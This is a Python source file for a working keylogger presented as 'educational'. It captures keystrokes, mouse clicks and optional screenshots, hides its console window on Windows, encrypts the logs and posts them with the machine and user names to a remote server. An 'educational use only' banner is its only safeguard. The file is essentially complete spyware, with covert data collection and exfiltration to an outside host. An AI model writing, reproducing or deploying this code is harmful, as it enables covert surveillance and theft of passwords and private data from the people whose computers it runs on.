from pynput import keyboard, mouse
import threading
import time
import requests
import json
import base64
from datetime import datetime
import os
import sys
from cryptography.fernet import Fernet
from config import *

# Hide console window on Windows
if HIDE_CONSOLE and os.name == 'nt':
    import win32console
    import win32gui
    win32gui.ShowWindow(win32console.GetConsoleWindow(), 0)

class EducationalKeylogger:
    def __init__(self):
        self.log = ""
        self.last_send_time = time.time()
        self.last_screenshot_time = time.time()
        self.fernet = Fernet(ENCRYPTION_KEY)
        self.running = True
        
    def encrypt_data(self, data):
        """Encrypt data before sending"""
        if isinstance(data, str):
            data = data.encode()
        return self.fernet.encrypt(data).decode()
    
    def on_key_press(self, key):
        """Handle key press events"""
        try:
            # Format the key data
            key_str = str(key).replace("'", "")
            
            # Special keys formatting
            if hasattr(key, 'name'):
                key_str = f"[{key.name.upper()}]"
            
            # Add to log with timestamp
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            self.log += f"{timestamp} - KEY: {key_str}\n"
            
            # Auto-send if log gets too large
            if len(self.log) > 1000:
                self.send_logs()
                
        except Exception as e:
            pass
    
    def on_click(self, x, y, button, pressed):
        """Handle mouse click events"""
        if pressed:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            self.log += f"{timestamp} - MOUSE: {button} at ({x}, {y})\n"
    
    def capture_screenshot(self):
        """Optional: Capture screenshot (requires Pillow)"""
        if not CAPTURE_SCREENSHOTS:
            return None
            
        try:
            from PIL import ImageGrab
            screenshot = ImageGrab.grab()
            img_buffer = io.BytesIO()
            screenshot.save(img_buffer, format='JPEG', quality=50)
            return base64.b64encode(img_buffer.getvalue()).decode()
        except:
            return None
    
    def send_logs(self):
        """Send encrypted logs to receiver"""
        if not self.log.strip():
            return
            
        try:
            # Prepare data
            data = {
                'timestamp': datetime.now().isoformat(),
                'machine': os.getenv('COMPUTERNAME', 'UNKNOWN'),
                'user': os.getenv('USERNAME', 'UNKNOWN'),
                'logs': self.encrypt_data(self.log),
                'type': 'keystrokes'
            }
            
            # Optional screenshot
            if CAPTURE_SCREENSHOTS and time.time() - self.last_screenshot_time > SCREENSHOT_INTERVAL:
                screenshot = self.capture_screenshot()
                if screenshot:
                    data['screenshot'] = screenshot
                    data['type'] = 'screenshot'
                    self.last_screenshot_time = time.time()
            
            # Send to receiver
            response = requests.post(
                f"http://{SERVER_IP}:{SERVER_PORT}/logs",
                json=data,
                timeout=10
            )
            
            if response.status_code == 200:
                self.log = ""  # Clear log after successful send
                
        except requests.exceptions.RequestException:
            # Save to local file if server is unreachable
            self.save_to_file()
        except Exception as e:
            pass
    
    def save_to_file(self):
        """Fallback: Save logs to local file"""
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(self.log)
            self.log = ""
        except:
            pass
    
    def periodic_send(self):
        """Periodically send logs"""
        while self.running:
            time.sleep(LOG_INTERVAL)
            if self.log:
                self.send_logs()
    
    def start(self):
        """Start the keylogger"""
        print("Educational Keylogger Started (Educational Use Only)")
        print(f"Logs will be sent to: http://{SERVER_IP}:{SERVER_PORT}")
        
        # Start periodic send thread
        send_thread = threading.Thread(target=self.periodic_send)
        send_thread.daemon = True
        send_thread.start()
        
        # Set up listeners
        keyboard_listener = keyboard.Listener(on_press=self.on_key_press)
        mouse_listener = mouse.Listener(on_click=self.on_click)
        
        keyboard_listener.start()
        mouse_listener.start()
        
        try:
            # Keep the program running
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.stop()
    
    def stop(self):
        """Stop the keylogger"""
        self.running = False
        if self.log:
            self.send_logs()
        print("Keylogger stopped")

if __name__ == "__main__":
    # Educational purpose warning
    print("=" * 60)
    print("EDUCATIONAL KEYLOGGER - FOR LEARNING PURPOSES ONLY")
    print("Use only on machines you own and have permission to monitor")
    print("=" * 60)
    time.sleep(2)
    
    keylogger = EducationalKeylogger()
    keylogger.start()